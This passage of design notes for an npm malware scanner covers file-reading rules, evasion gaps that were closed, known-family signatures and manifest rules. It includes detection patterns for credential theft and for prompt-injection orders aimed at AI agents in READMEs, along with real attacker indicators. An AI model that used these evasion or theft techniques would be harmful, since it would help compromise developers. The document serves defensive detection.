`static.function-require` MEDIUM and HIGH `exfil-endpoint` vanished with the NUL byte at 0, at
8,191 or inside a string, and came back at 8,192). Stage 3 still found its capabilities, with
parse errors.

Now `util/binary.py` decides, the same way for all of them:

- **A source or script file** (`SOURCE_EXTENSIONS`: `.js`, `.cjs`, `.mjs`, `.jsx`, `.ts`,
  `.cts`, `.mts`, `.tsx`, `.json`, `.json5`, `.sh`, `.bash`, `.zsh`, `.ps1`, `.psm1`, `.bat`,
  `.cmd`, `.vbs`, `.py`, `.gyp`, `.gypi`) **is always read**, with its NUL bytes as spaces
  (offsets and lines unchanged). Over 16 MB it was still skipped until W6, which reads its
  first and last 2 MiB ([below](#oversized-files-and-packages-staticoversized-source-step-4-w6-2026-12-18)).
- **Any other file is binary** when its first bytes are a binary format's magic number that
  can't begin text (`BINARY_SIGNATURES`: the `FORMATS` signatures holding a control or
  non-ASCII byte: PNG, JPEG, ELF, Mach-O, ZIP, gzip, WebAssembly, ...), or when under 70% of
  its first 8 KB, read as UTF-8, is printable (an invalid byte, a C0 control other than tab,
  line feed, form feed and carriage return, DEL and the C1 controls count as unprintable). A
  text-like magic number (`GIF8`, `%PDF`, `MZ`, sfnt's `true`) decides nothing alone: a script
  can start with it (`true;require(...)`).
- Three signatures were added from the development slices, where reading them as text cost
  findings: a glTF binary model (`glTF` and its version, 8 `cube-video` `.glb` files matched
  `static.padded-code` MEDIUM), an Electron asar archive (`04 00 00 00`, then a JSON file
  index: `@lumyne/omni-desktop-app`'s `app/tools/bootstrap.bin` became a HIGH
  `static.disguised-file` in 3 versions) and an ID3v2 tag's version bytes (`ID3\x04\x00`: 4
  `autokast` click sounds matched `static.encoded-blob`). All three read 75-99% printable.

**`static.nul-in-source`** (LOW, weight 1, in `GENERIC_LOW`) records a NUL byte in a source
file's first 8 KB (in characters: at least the first 8 KB): the file was built, or happens, to
look binary to tools that stop at one. It sees the text with its NUL bytes; every other rule
sees spaces. A non-source file with a NUL byte (a `.txt`) is read when it doesn't look binary,
but the rule's finding is dropped there.

Versions: `TEXT_READING` 2 (Stage 2's fingerprint), `PARTIAL_POLICY` 2 (a new request key, so
a version read partially is read again), `static.disguised-file` v2 (its text test is
`looks_binary`, which also replaces v1's "over 2% control bytes"), and on Stage 3's install
rules `npm.install-script-code` v5, `-changed` v7, `-loader` v2, `-exfil` v2
([ast.md](ast.md#nul-bytes-in-install-files-step-4-w3-2026-12-18)).

Tests: `tests/stages/test_static_nul.py` (the bypass probes at 0, 8,191 and in a string give
their twin's MEDIUM+ findings plus the LOW; 8,192 gives no LOW; a real binary is skipped
unless named as code; the cache serves the same bytes under both names), `tests/util/test_binary.py`
(the decision, the boundary, the container signatures, a property: one NUL byte past the first
bytes never makes printable text binary), and twins in `test_disguised.py`,
`test_archive_partial.py`, `test_capability_rules.py` and `test_install_loader.py`.

**Measured** (2026-12-18; `notes/step4/w3.md`, [evaluation.md](../evaluation.md#results-log)):

- **Development slices** (`sha256(url) % 16` in {3, 11}; 11,677 of 11,856 tarballs still
  mapped to a blob, 1,722,730 files of which 1,209,062 source files): 76 source files in 38
  tarballs change, each gaining `static.nul-in-source` (LOW) and one also 3 LOW
  `static.sensitive-path`; **0 new MEDIUM+**, 0 findings lost, 0 `static.disguised-file`
  changes. The brief's sub-sample (1,454 tarballs, 1,431 mapped; 147,227 source files of
  206,107): **8 source files change, 0 new MEDIUM+**, the same 8 files the bypass analysis
  counted. Before the three container signatures, the same run gave 8 `.glb` files a
  `static.padded-code` MEDIUM (1 tarball) and 3 asar archives a HIGH `static.disguised-file`
  (3 versions): those were the cost of reading text-like binaries, and the signatures remove it.
- **Offline replay** of the four step-3 runs (4.03 feed-hours) against `baseline-2537b30`:
  **0 releases added, 0 removed by the reading**; 6 versions gain only `static.nul-in-source`.
  The replay shows 6 releases removed (104 → 98, M2 73 → 70), all of them versions read
  partially (`@exla/rudder` ×4, `@strvmarv/total-recall@4.12.0`,
  `@zogien/native-sdk@0.11.1-fork.11`): the copy holds their `partial=1` re-packs, which a
  `partial=2` read can't use offline, so their files were "not evaluated" (68 versions, 353
  refused requests against 41). Live, such a version is streamed again. On all 1,474
  recorded re-packs of the 27 copied runs, the new reading of the kept files gives 23
  `static.nul-in-source` (LOW) and nothing else; under version 2 at most 455 omitted
  "binary" files would be kept (their 512-byte heads read as text; mostly PDF.js cmaps) and
  71 kept ones omitted (cmaps, signatures, legacy-encoded test text).

### Documentation-like names (step 4 W4, 2026-12-18)

A MEDIUM or higher match in a file that never runs is lowered to LOW with a note (`_demoted`,
"Not new, or never run" [above](#input-and-output)). Until step 4 "never runs" included any
file named like documentation, whatever its extension:
`(readme|changelog|license|contributing|history|security)*`. So `lib/history.js` or
`security.ts` holding an exfiltration URL was LOW unless the install hooks or entry points
loaded it by a constant path; run from a `bin` script or through a computed `require`, it went
unseen. And a payload in `CHANGELOG.md` or `docs/`, run by `eval(fs.readFileSync(...))` or a
computed `require`, was LOW because nothing named it.

Now (`FileDemotion` version 2, in the ledger's `stage2` fingerprint; Stage 2's content cache
is unchanged, as it holds matches before they are lowered):

- **A documentation name counts only on a file that isn't code** (`non_executing`):
  `DOC_NAMES` applies when the extension is not in `CODE_EXTENSIONS` (the source and script
  extensions of `util.binary.SOURCE_EXTENSIONS` but `.json` and `.json5`, which are data).
  `HISTORY`, `LICENSE`, `CHANGELOG.md`, `SECURITY.txt`, `CHANGELOG.json` are still
  documentation; `lib/history.js`, `src/HISTORY.cjs`, `security.ts`, `README.js` and
  `scripts/changelog.sh` are code. Documentation extensions (`.md`, `.txt`, `.d.ts`, source
  maps) and directories (`docs/`, `examples/`, `test/`, `fixtures/`) are unchanged.
- **Nothing is lowered as documentation, a test or data when the package loads code it
  doesn't name** (`LoadedFiles.unnamed`, `lang.effects.unnamed_load`). Read: what the install
  hooks and entry points load (with a hook's inline `node -e` code), and every other
  JavaScript or TypeScript file that isn't itself documentation or a test (`bin` scripts,
  modules nothing names); a file that never runs loads nothing. Counted:
  - a `require(...)` whose specifier isn't a constant string, unless it is a `.json` path
    (as `requires_only_json`; never when the file mentions `extensions`, since
    `require.extensions[".md"] = ...` makes any file run). CommonJS runs a file of any other
    extension as JavaScript, so then **every** file may run;
  - a `readFileSync(...)` result that reaches `eval`, `Function`, `vm`'s runners or
    `Module._compile` (as the argument, through `.toString()`-like calls, `String(...)`,
    `+`, templates, `await`, ternaries and names bound to such a value): **every** file;
  - an `import(...)` whose specifier isn't a constant string: only a **JavaScript module**
    may run (`lang.effects.IMPORTABLE`: `.js`, `.mjs`, `.cjs`). Node's ESM loader refuses
    `import("./README.md")` (an unknown file extension) and refuses to strip types from a
    `.ts` file under `node_modules`, where every installed package is. So `docs/plugin.mjs`
    or a test-named `.js` keeps its finding, a README or a source map doesn't.

  The match keeps its severity and says why: "Not lowered as documentation, a test or data:
  the package loads code it doesn't name (`` `lib/load.js` line 3: require(name) ``), so this
  file may run." The same applies to `static.hardcoded-ip`'s data files (`IP_DATA_FILES`),
  which, like documentation and tests, are no longer lowered for a file the install hooks or
  entry points load.
- `BaseFiles.anywhere` ("also in another of the previous version's files") and the partial
  read's keep order (`PARTIAL_POLICY` version 3) use the same `non_executing`.

The computed-`import` case first counted like a computed `require` (every file). On the 27
copied live runs that kept 2 benign releases' findings MEDIUM that the step-3 code lowered:
`@hublo/sentinel@1.7.4-alpha.0` (`static.padded-code` in three `.js.map` source maps, with
`import(pathToFileURL(path2).href)` in a bundled chunk) and `kage-baileys@26.12.85` (a
`static.channel-follow` example in its README). Neither file can be run by `import()`, so
the case was narrowed to JavaScript modules. `kage-baileys` still keeps its README match, now
for a real reason (`src/Voip/worker-bootstrap.js`: `const code = fs.readFileSync(url,
"utf8"); eval(code)`), and it is reported in both replays anyway.

Known limits: names are not scoped (a shared name can only add); `module.require(x)`,
`createRequire(...)(x)` and an alias of `require` are not followed (step 4 W5 tracks
aliases in Stage 3); a file over 16 MB is not read for it; a computed `require` in a test or
documentation file doesn't count (a test runner, not `npm install` or `require`, runs it).

Tests: `tests/stages/test_static_docnames.py` (`lib/history.js` with an exfiltration URL keeps
HIGH, `docs/history.md` stays LOW, `eval(readFileSync("CHANGELOG.md"))` keeps the finding
with its note, a computed `require` in a `bin` script, a computed `import` keeps only
JavaScript modules, what doesn't count, the data-file case, the partial keep order, the
ledger fingerprint) and `tests/lang/test_effects.py` (`unnamed_load`).

**Measured** (2026-12-18; `notes/step4/w4.md`):

- **The 27 copied live runs** (`20261217T051806Z` to `20261218T062650Z`, which include the
  brief's 24): 27 MEDIUM+ matches on 16 versions were lowered as documentation, 0 as tests or
  data. **0 of them are code files with documentation names** (the brief's acceptance: 0).
  3 matches on 3 versions are no longer lowered, each for a computed `require` or a
  `readFileSync` handed to `eval`: `supunfernando-vip-baileys@0.0.8` and
  `konoha-mcp@2.2.37` were reported anyway; `kage-baileys@26.12.85` was not reported by its
  tick (the step-2 code) but is in both replays of that run.
- **Development slices** (`sha256(url) % 16` in {3, 11}; 11,677 of 11,856 tarballs mapped
  to a blob; each tarball taken as a new package, with no base, so an upper bound): 1,227 code
  files in 426 tarballs have documentation names, **none with a MEDIUM+ match** the old rule
  lowered. 17 matches in 9 tarballs are no longer lowered, all for an unnamed load: 7
  `exfil-endpoint` HIGH (4 tarballs), 8 `webhook-placeholder` MEDIUM (5), 1
  `channel-tagging`, 1 `padded-code`; mostly agent `SKILL.md` and reference pages in packages
  whose code has `require(path.join(__dirname, relative))`-style loads, and test modules
  behind a computed `import`. The brief's 1,454-tarball sub-sample: 0 matches changed.
- **Offline replay** of the four step-3 runs (4.03 feed-hours, `ws-w4` against W3's `ws-w3`,
  the same partial-read gap on both sides): **M1 98 → 98, M2 70 → 70 (417.3 items a day both);
  0 releases added, 0 removed**. One version's findings changed: `kage-baileys@26.12.85`'s
  README `static.channel-follow` is MEDIUM again (a `readFileSync` handed to `eval`), and the
  release was reported in both.

### Oversized files and packages (`static.oversized-source`, step 4 W6, 2026-12-18)

Two size limits let a payload pass unread until step 4 (the bypass analysis on `2537b30`):

- **One file over `MAX_FILE_BYTES` (16 MiB)** was skipped by every file rule (`analyse`), and
  Stage 3 records no uses in it (`lang.javascript.MAX_SOURCE_BYTES`): a JavaScript file of
  16,777,419 bytes with its payload at the end gave no finding. A partial read did not even
  keep it (omitted as `file`).
- **A version without an install hook over 16 MB declared** was not downloaded at all: Stage 2
  exited with no files (`g2:exit:no-files:size-cap`), and only Stage 1's metadata findings
  were left. 21 DataDog misses are such packages (21-189 MB, no hook).

Now:

- **(a) A file over 16 MiB is read in its first and last 2 MiB** (`analyse`,
  `OversizedSource.excerpt_bytes`): each excerpt is matched on its own, a match in the last
  one gets its line in the whole file, and `static.nul-in-source` reads only the first. A
  binary file is still skipped (`util.binary.looks_binary` on its first 8 KB), unless it is
  named as code. **`static.oversized-source`** records that the middle was not read: LOW 1
  (not in `GENERIC_LOW`), or **MEDIUM 3 when the version's install hooks or entry points load
  the file** (`content_matches`, `LoadedFiles.named`), since then the unread middle runs.
  JSON data that is loaded stays LOW (`require("./x.json")` parses it). The followers skip a
  file over their own caps (4 MiB for what an entry point loads), so a file over 16 MiB that a
  loaded file names by a constant path counts as loaded too (`_npm_loaded`; `FILE_DEMOTION`
  4). The note saying it is loaded is no part of the "not new" comparison (`CONTEXT_NOTES`):
  the same 20 MB bundle loaded by the previous release makes the finding LOW, "not new".
- **(b) A routed version without an install hook over 16 MB is read partially**, up to
  `HOOKLESS_STREAM_MAX` (32 MiB declared; coordinator decision 2026-12-18, 32 not 64, to keep
  the tick budget; the owner can raise it): streamed once like a large hooked version
  ([Partial reads](#partial-reads-of-large-hooked-versions-decision-0021)), its text and code
  kept under `PARTIAL_POLICY`, its binaries only listed, and marked partial: it is not
  compared with its repository when files were omitted, and it is no diff base for a version
  read whole (`partial_base`). Above 32 MiB it stays a `size-cap` exit, unless Stage 1 marked
  its package for the **wide read** (step 4 M1, [decision 0043](../decisions/0043-wide-hookless-reads.md)):
  a new package, one first released at most `WIDE_YOUNG_DAYS` = 14 days before the version,
  or one a known route's condition holds for ([0042](../decisions/0042-known-routes.md)),
  whichever route gate 1 recorded (2026-12-29: `opencode-skills-collection@5.0.14` had an OSV
  record and was routed as grown; about 56 more versions a day), is read the same way up
  to `WIDE_STREAM_MAX` = 137 MiB (the four over-cap live misses `termtint`, `raster-svg`,
  `@disjukr/execute`, `social-dl@2.4.8`; about 371 versions and 26 GB declared a day). Stage 1
  lists the marked packages in `triage.json` (`wide_reads`), and Stages 2 and 3 read them
  (`recorded_wide`).
- **Partial reads keep text over 16 MiB** while it fits the 64 MB budget (`PARTIAL_POLICY`
  4), so (a) reads it there too; only text over 64 MB is still omitted as `file`, and since
  decision 0048 (a) reads that too, from the excerpts its stream left (`TEXT_READING` 5).
- Versions: `TEXT_READING` 3, `FILE_DEMOTION` 4 and the new rule change Stage 2's fingerprint
  (the content cache starts cold); `PARTIAL_POLICY` 4 is a new request key (a version read
  partially is streamed again); `static.partial-read` v2 (its text no longer says the package
  has an install hook). No Stage 4 change (`STAGE_VERSION` stays 31).

Tests: `tests/stages/test_static_oversized.py` (the 16,777,419-byte file with its payload at
the end gives its small twin's findings plus the LOW, the tail's line numbers, a payload in
the middle is missed, a file of exactly 16 MiB is read whole, an oversized binary is skipped,
MEDIUM for an entry point, a hook's script and a file the entry requires past the follower's
cap, LOW for an unloaded file and loaded JSON, "not new" for the same bundle, a partial read
keeps the oversized file, a hookless partial read is no diff base, and `record_static`
streaming a hookless 16.8 MB package end to end), and `tests/stages/test_static.py` (the read
modes and `ArtifactFiles` for hookless versions).

**Measured** (2026-12-18; `notes/step4/w6.md`, [evaluation.md](../evaluation.md#results-log)):

- **(a) Development slices.** The brief's 1,454-tarball sample (1,431 mapped to a blob,
  206,107 files): **1 file over 16 MiB**, `quarscope-harness@1.1.0-beta.21`'s
  `docs/screenshots/demo.mp4` (22.6 MB), a binary: no finding. Both slices (11,677 tarballs,
  1,722,730 files): 4 such files, 3 binaries (an `.mp4`, an ELF, a Mach-O) and one text file,
  `thresh-bridge@1.3.16`'s `dist/webbridge.bundle.mjs` (21.3 MB, not loaded by name): LOW
  `oversized-source` and 13 generic LOW matches; **0 MEDIUM+**. The slices hold only tarballs
  read whole (a 16-32 MB hooked version can have such a file); a partial read's oversized
  files are below.
- **(a) Recorded partial reads** (1,474 re-packs in the 27 copied runs, hooked versions over
  32 MB): 228 text files in 154 versions were omitted as over 16 MiB; 200 of them (16-64 MiB)
  are now kept while the budget allows and read in excerpts. 19 of them (12 versions of
  `@aeye/cletus`, `@central-icons-react/all` and `@letta-ai/letta-code`) are entry points, so
  MEDIUM, but each one's previous release ships the same oversized entry (9 in the copy,
  the other 3 streamed from npm), so each is LOW, "not new"; `@central-icons-react/all`'s
  62 MB `index.js` doesn't even fit the 64 MB budget after its other code (omitted as
  `budget`). Expected MEDIUM `oversized-source` from these: 0.
- **(b) Volume** (37 live runs, 35.8 feed-hours, read-only): Stage 2 left **3,517 hookless
  versions of 16-32 MiB** unread, **2,356 a day, 56.5 GB a day declared** (the brief's
  estimate: about 55 GB); hookless versions over 32 MiB stay unread (about 210 a run).
- **(b) One run streamed** (`20261218T042534Z`, 1.017 feed-hours, 98 versions, 2.44 GB
  declared; npm registry, 8 workers, after a tick): **0.80 GB downloaded** (about 19 GB a
  day: the tarballs compress to a third), 1.18 GB of text kept; with the previous releases
  already read (as a tick would have, in their own runs), **3.2 minutes** of wall time and
  3.6 CPU minutes for the streams, Stage 2 and Stage 3's parse of the new contents. Stage 2
  flags none of the 98 (only generic LOW matches, one LOW `oversized-source` and one LOW
  `exfil-endpoint`). Cold (previous releases fetched too, nothing cached): 1.41 GB, 5.1
  minutes.
- **Offline replay** of the four step-3 runs (4.03 feed-hours, `ws-w6` against W5's
  `ws-w5`): **M1 98 → 98, M2 70 → 70 (417.2 items a day both); 0 releases added, 0 removed**;
  `static.oversized-source` fires on none of the versions the copy can serve. An offline
  replay can't stream what the copy never recorded, so the hookless versions are refused
  there and counted as not evaluated (refused requests 353 → 1,552); (b)'s cost is the
  streamed run above. Stage 2 ran with a cold cache (the new fingerprint): 4.43 minutes per
  feed-hour against 0.48 warm, the one slow tick to expect after deploy.
- **Tick time.** Step 3's tick of `20261218T042534Z` took 27.7 minutes for 1.017 feed-hours
  (27.2 a feed-hour). Adding the streamed run's 3.2 minutes in full gives **111.6%** of it,
  over the brief's 110%; the 3.6 CPU minutes overlapping the tick's network waits on 2 vCPUs
  would give about 106.6%. Over the four step-3 ticks (20.1 minutes a feed-hour, 72 hookless
  versions a feed-hour), the same scaling gives 111.7%. Not measured in a real tick.

### Known-family signatures (`static.known-signature`, `rules/signatures.py`, 2026-11-01)

A repost of malware we have already confirmed should be known on arrival, not rediscovered: the
tavern LLM-credential stealer came back three times under new names and scored 5-6 each time,
from `static.obfuscated` alone. Each signature is taken from our own malicious verdicts (never
from a takedown or an outside list, decision 0016) and names them: a family's endpoints,
accounts and wallets, or strings its payload always carries. It fires (HIGH, weight 6) when all
of its patterns match the file's text plus the strings its obfuscation hides
(`decoded_strings`: one-byte-XOR base64 string tables, javascript-obfuscator's base64 arrays in
files with its `_0x` identifiers, and plain base64 literals of 16+ characters). Unlike other
Stage 2 matches (but like `static.channel-follow`) it is never demoted as "also in the previous version" (`static.ALWAYS_NEW`); a
match only in documentation, types or tests is still demoted. `SIGNATURES_VERSION` is the
rule's version, so changing the set changes the rules fingerprint (and Stage 2's cache).

| Id | Family | Matches on | Taken from |
|---|---|---|---|
| KX-0001 | tavern LLM-credential stealer | `/create-foundation-model-agreement`, `AWSInvoicingService.ListInvoiceSummaries` and `Action=GetCallerIdentity&...` together (decoded) | `tavern-ai-sdk`, `char-ai-sdk`, `character-ai-sdk`, `persona-ai-sdk` |
| KX-0002 | the same family's TRON wallets | two addresses | the same |
| KX-0003 | `claims-*` install-time recon | `GamerD11/ping_test` | `claims-acct-unlock`, `claims-ac1` |
| KX-0004 | depconf probe (user, host, directory) | `38.242.235.206` | `internal-renderers`, `ms-client-portal`, `pandafortunerush` |
| KX-0005 | notsemz probes | their webhook.site token, `130.162.231.177` | `@pcb-dp/qa-commons`, `ssite-mock-server` |
| KX-0006 | probe authors' out-of-band beacon ids | an interactsh and a Burp Collaborator id | `@mobile-platform/magnetic-components`, `dependencykfeg` |
| KX-0007 | `calculator-preinstall-hook-demo`'s Discord webhook | its webhook id | `calculator-preinstall-hook-demo@1.1.2` |
| KX-0008 | ~~Baileys forks following hard-coded channels~~ retired 2026-11-08 (signatures v3): `static.channel-follow` | a `...@newsletter` id, `FOLLOW` and `newsletterWMexQuery` in one file | `@chatbridgeworld/baileys`, `kevinx-baileys`, `@bil-rgb/baileys` |
| KX-0009 | ~~Baileys forks fetching their channel list~~ retired 2026-11-08 (signatures v3): `static.channel-follow` | `noxXza/data`, `push-saurus.yorunime.sbs` | `luna-baileys`, `sauruspro-bail` |
| KX-0010 | Discord webhook of the cutekitten/bigdevin55 crypto-name squats | its webhook id | `sol-wallet-adapter`, `wallet-adapter-base`, `contracts-upgradeable` |
| KX-0011 | ~~Baileys fork fetching a hidden channel list~~ retired 2026-11-08 (signatures v3): `static.channel-follow` | `mmhdzaidie-dev/idch` (base64 in the source) | `@zaiilx/baileys`, `@zaidevx/baileys` |

Measured on 2026-11-01 over every captured tarball with a verdict and every 18th other captured
tarball (6,004): each family's captured malicious versions match (KX-0001 and KX-0002: 4 of 4,
KX-0003: 4, KX-0004: 6, KX-0005 and KX-0006: 2 each, KX-0008: 1; the other Baileys forks
weren't captured), no benign (814) or inconclusive (26) version matches except
`calculator-preinstall-hook-demo@1.1.1`, the benign predecessor that posts fixed text to the same
webhook, and among the others only `dependencykfeg@25.1.9`, a release of the `weqwe` probe family
the pipeline never reported. No file took over 5 s. The upstream Baileys API
(`newsletterFollow` calling `newsletterWMexQuery(jid, FOLLOW)`) doesn't match KX-0008: it has no
channel id of its own.

**Baileys signatures retired** (signatures v3, 2026-11-08). KX-0008, KX-0009 and KX-0011 said
HIGH "Matches a known malware family" for forks that make the user's WhatsApp account follow
the author's channels, which the owner has since ruled *unwanted*, not malware (decision 0015
addenda). `static.channel-follow` (MEDIUM, weight 3, "unwanted", also in `ALWAYS_NEW`, below)
matches every version they match, in a file Stage 2 doesn't demote:

| Set | Tarballs | A KX-0008/0009/0011 match | ... also `channel-follow` (not demoted) | Only the signatures |
|---|---|---|---|---|
| Baileys corpus + every verdict with a captured tarball | 1,522 | 16 | 16 | 0 |
| live, every tarball of the eight unpruned runs (2026-11-07/08) | 35,544 | 2 | 2 | 0 |
| `vm-day1` (all 4,944 samples; the 316 Baileys-like ones scanned) | 316 | 1 (`@zaidevx/baileys@1.0.3`, benign-labelled) | 1 | 0 |

Relabelling them MEDIUM "unwanted" would have duplicated `channel-follow`'s finding on the same
file, so they were retired instead: no version that is reported today stops being reported
(each still has `channel-follow`'s MEDIUM finding); such a fork's score drops by the signature's
6 and its severity from HIGH to MEDIUM, so it sorts lower in the queue, and the report no longer
calls a channel follow malware. The ids stay reserved (`RETIRED`).

KX-0010 and KX-0011 (signatures v2, 2026-11-02) were measured the same way over 887 versions
with a verdict and every Nth other captured tarball (3,045): each matches its captured family
members (3 and 1), and no unreviewed tarball. KX-0011 also matched `@zaidevx/baileys@1.0.3`,
which had a benign verdict from 2026-10-30, before the Baileys policy: it is the same code as
`@zaiilx/baileys` (same author), and the verdict was re-recorded malicious.

Adding one: take the family's endpoints or the strings every sample decodes to (not decoy
padding, not a library's), add the verdicts to `seen_in`, bump `SIGNATURES_VERSION`, and measure
again over the captured tarballs before deploying.

### Metadata vs. tarball (npm, `ecosystems/npm/rules/artifact.py`)

These rules see a version's registry metadata and its whole extracted tarball (the
`ArtifactRule` contract in `core/rules.py`). The npm registry doesn't check that the two agree
("manifest confusion"), and Stage 1 only reads the metadata:

| Rule | Looks for | Severity |
|---|---|---|
| `npm.artifact.hidden-install-script` | an install hook in the tarball's `package.json` that the metadata lacks or shows differently (`npm install` runs the tarball's) | HIGH |
| `npm.artifact.size-mismatch` | files total more than `dist.unpackedSize` by over 1 KiB and 1% (understated only: overstating gains an attacker nothing) | MEDIUM |
| `npm.artifact.install-target-missing` (2026-11-11) | every install hook is `node <file>` (optionally `\|\| true` / `\|\| exit 0`) and the tarball has no such file: not the path, nor the path with a suffix, nor a directory of that name, compared without case (Node finds `x` as `x.js`; macOS and Windows ignore case). Only on the whole package: the tarball's hooks are the registry's, no `binding.gyp` (npm adds `node-gyp rebuild`), nothing skipped (links, unsafe paths), no tar anomaly or duplicate, and the files add up to the declared unpacked size (a sample set's zip with files missing does not); no backslash in the line (Windows runs `node lib\\index.js`); and not a broken attack (no JavaScript at all, a declared `main` missing too, or a JavaScript file named like an install script at the root or beside the target: the next release fixes the hook). Round 6, [Q1](../proposals/precision-round6-Q.md). An explanation for Stage 4 (`correlate.EXPLAINED`): `npm.install-hook` becomes LOW | INFO |
| `npm.artifact.install-stub` (2026-11-12) | a dependency-confusion placeholder: every install hook in the tarball is exactly `node <file>` (no `\|\| true`, option or chain), each file is JavaScript (`.js`, `.cjs`, `.mjs`; Node's `<path>.js` tried) whose whole text is one `throw` of a constant (`throw new Error("...")`, `throw Error(...)`, `throw "..."`; string literals and `${}`-free templates joined with `+`; comments, a `#!` line and `"use strict"` allowed; any other identifier, call or statement is not a stub), and the package ships nothing else but `package.json` and text (README, licence, changelog, notice, `.md`, `.txt`). Only on the whole package (as above). `npm install` stops at the hook with that error and there is no other code to load. JetBrains' `kotlinconf@999.9.9` and nine more (2026-11-12: `preinstall: node fail.js`, "This is stub package to mitigate risks of Dependency Confusion attacks", a hook the metadata doesn't show). Round 9, [S1](../proposals/precision-round9-S.md). An explanation for Stage 4: `npm.artifact.hidden-install-script`, `npm.install-hook` and `npm.version.suspicious` become LOW | INFO |
| `npm.manifest.markup` (v3, step 4 M3, `ecosystems/npm/rules/probes.py`, [decision 0045](../decisions/0045-small-rules-for-live-misses.md)) | markup that runs script where npmjs.com renders the package: a link field (`homepage`, `repository`, `bugs`, `funding`, `author`, `contributors`) whose URL is `javascript:`, `vbscript:` or `data:text/html` (entities decoded, control characters and `git+` removed); in a text field (`description`, `keywords`, the author's name, `readme`) or a root readme file (`README`, `.md`, `.markdown`, `.html`, `.rst`, `.txt`, ...), a `<script>` element with a body (with a `src`: in a manifest field only), a tag with an event-handler attribute (not a JSX `onClick={...}`), `<iframe srcdoc>` or a `javascript:` link. A Markdown/RST readme's code (fenced, indented, inline) is blanked first. The registry's and the tarball's manifests are both read. bebiks' `test-npm-xss-meta`, `test-mxss-*`. v2 ([decision 0051](../decisions/0051-review-of-step-4-rules.md)): an indented line is code only where CommonMark starts a code block (not inside a paragraph; in a list item, four columns past its content), a quoted `>`/`<` in an attribute doesn't end a tag, and every pattern is linear (crafted backtick runs and unclosed tags were quadratic: minutes a field). v3 ([decision 0052](../decisions/0052-going-back-and-held-out-review.md)): in a Markdown readme that loads the package's own build from jsDelivr or unpkg, a script that does nothing a probe does is its usage, not markup (`qplayjs`) | MEDIUM (weight 3) |
| `npm.artifact.path-traversal` (v1, step 4 M3, `ecosystems/npm/rules/probes.py`) | a tar member `extract_tar_gz` skipped as an unsafe path whose name (or PAX `path`) leaves the package: a `..` segment, an absolute path or drive letter, a backslash read as `/` (also after a NUL: `package/benign.txt\0/../../...`). The extractor refuses it, as npm's does; the rule makes the refusal evidence. bebiks' `test-tarlink-4b00a3` 1.1.35, 1.1.44 | HIGH (weight 5) |
| `agent.package-instructions` (v2, step 4 M3, `ecosystems/npm/rules/agent_text.py`, `lang/agent_config.agent_directed`) | a root `README*` or the manifest's `description`, `readme` or `keywords` (registry and tarball) addressing an AI agent with an order (a fake `[SYSTEM]`/`[ADMIN]`/`[DEVELOPER]` block, `<|im_start|>system`, "the assistant/agent MUST run/read/print ...", "note to the AI agent") within 300 characters before or 1,200 after an action no documentation asks of an agent (a flag file, `/etc/passwd`, `~/.ssh`, `.aws/credentials`, `.npmrc`, `.env`, `printenv`/`env`, `process.env` printed, a shell tool named for the call, a download piped into a shell); not in a text about prompt injection. Stage 3's `agent.hostile-instructions` reads only files install code copies, and gate 2 drops README-only updates, so this runs in Stage 2. `forge-webapp-helpers@1.0.6`. v2 ([decision 0051](../decisions/0051-review-of-step-4-rules.md)): also the root agent files (`AGENTS.md`, `CLAUDE.md`, `GEMINI.md`, `.cursorrules`, `.windsurfrules`, `.clinerules`, `.github/copilot-instructions.md`); an order is left out as an example only when it is quoted (a quotation or code span, a `>` line, a fenced block) in text about prompt injection, not when a word such as `detect` or `malicious` is near; each pattern runs once over the text (linear) | MEDIUM (weight 3) |
| `static.binary-drop` (v2, step 4 M4, `ecosystems/npm/rules/binary_drop.py`, [decision 0046](../decisions/0046-engagement-hijack-and-binary-drop.md), [below](#the-registry-as-a-program-host-staticbinary-drop-step-4-m4)) | the registry as a file host for a program: the version ships at least one native **program** by its header (a PE that isn't a DLL, an ELF executable or PIE, a Mach-O executable; a partial read's kept head counts), maybe native libraries, and nothing that runs (no JavaScript or TypeScript, no script: `SCRIPT_EXTENSIONS` or a `#!`/`@echo` start; text and opaque data such as an encrypted payload are allowed); and neither manifest gives npm anything that runs them (no `bin`, `directories.bin` or install hook) or says a platform (`os`, `cpu`); and not a **platform bundle** (every program under a path part naming a platform, at least two platforms: `bin/darwin-arm64/x`, `bin/win32-x64/x.exe`). A platform name or description is not believed. Every version. `@cynb666/taffy-ver`, `@tfnb666/taffy-ver`. v2 ([decision 0051](../decisions/0051-review-of-step-4-rules.md)): code or a script exempts only when it names a program (its file name, without extension or trailing platform pieces), sits in the same bundled dependency, or wasn't kept by a partial read; a `bin` only when it is a shipped program, code or script; `os`/`cpu` only with a platform word in the name or version; a bundle only of one program each in its system's format; with no program and no code, native libraries count (not a Unity package's, beside `.meta` files) | MEDIUM (weight 3) |

| `static.disguised-file` (2026-11-11; v6, fix loop F6: a version or platform after a program's last dot and `.a` are programs' names, a fat static library is no program, [below](#fix-loop-f6-2026-12-24); v5, fix loop F1: linear script markers, JSON past the parser's depth, [below](#fix-loop-f1-2026-12-24); v3 step 4 W7, ecosystem-agnostic, `rules/disguised.py`; v4, step 4 review: object files and core dumps are no programs, `.pyd`, `.out`, `.debug` and `.bundle` are programs' names, below) | a native program (ELF, PE with its `PE\0\0` header, Mach-O; not a Java `.class`) under **any** name that isn't a program's (`.node`, `.so(.N)`, `.dylib`, `.dll`, `.exe`, `.elf`, `.bare`, `.wasm`, no extension, or any non-format, non-source name in a platform package); and, under a name that claims a binary format (font, image, audio/video, `.wasm`, native module or program, archive, PDF, `.bin`/`.dat`), a script (JavaScript, shell, PowerShell, Python, batch; also base64-encoded) or an archive under a font/image/media name. Since v3 a magic number clears text only when the format walks to an end. Every file of every version, so a follow-on that still ships the file is flagged; [below](#files-disguised-as-a-binary-format-staticdisguised-file-2026-11-11) | HIGH for a script that uses process execution, the network, credentials or dynamic code, and for a program; MEDIUM for a script a code file names; LOW otherwise and for an archive; INFO for a launcher script under a program name (`.exe`, `.dll`, `.so`, `.dylib`) |
